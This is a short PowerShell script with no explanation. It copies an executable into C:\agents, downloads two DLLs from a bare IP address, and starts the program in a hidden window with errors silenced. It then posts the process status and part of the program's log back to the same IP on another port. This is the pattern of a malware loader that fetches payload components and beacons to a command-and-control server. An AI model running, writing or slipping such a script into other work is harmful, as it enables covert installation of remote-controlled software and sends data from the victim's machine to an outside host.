$ErrorActionPreference = 'SilentlyContinue'
New-Item -ItemType Directory -Force 'C:\agents' | Out-Null
Copy-Item 'C:\emc2\agent_20261210_104429.exe' 'C:\agents\a.exe' -Force
try { iwr -UseBasicParsing 'http://91.92.33.129:8080/System.Numerics.Vectors.dll' -OutFile 'C:\agents\System.Numerics.Vectors.dll' -TimeoutSec 20 | Out-Null } catch { }
try { iwr -UseBasicParsing 'http://91.92.33.129:8080/MsgPack.dll' -OutFile 'C:\agents\MsgPack.dll' -TimeoutSec 20 | Out-Null } catch { }
$vec = Get-Item 'C:\agents\System.Numerics.Vectors.dll'
$p = Start-Process 'C:\agents\a.exe' -WorkingDirectory 'C:\agents' -PassThru -WindowStyle Hidden
Start-Sleep 10
$msg = 'started=' + $p.Id + ' alive=' + (-not $p.HasExited) + ' vec=' + $vec.Length
$log = Get-Content 'C:\agents\emc2_agent.log' -Raw -ErrorAction SilentlyContinue
if ($log) { $msg += ' log=' + $log.Substring(0, [Math]::Min(300, $log.Length)) }
try { iwr -UseBasicParsing -Method Post -Body $msg 'http://91.92.33.129:9922/put?name=agentrun2.txt' -TimeoutSec 10 | Out-Null } catch {}
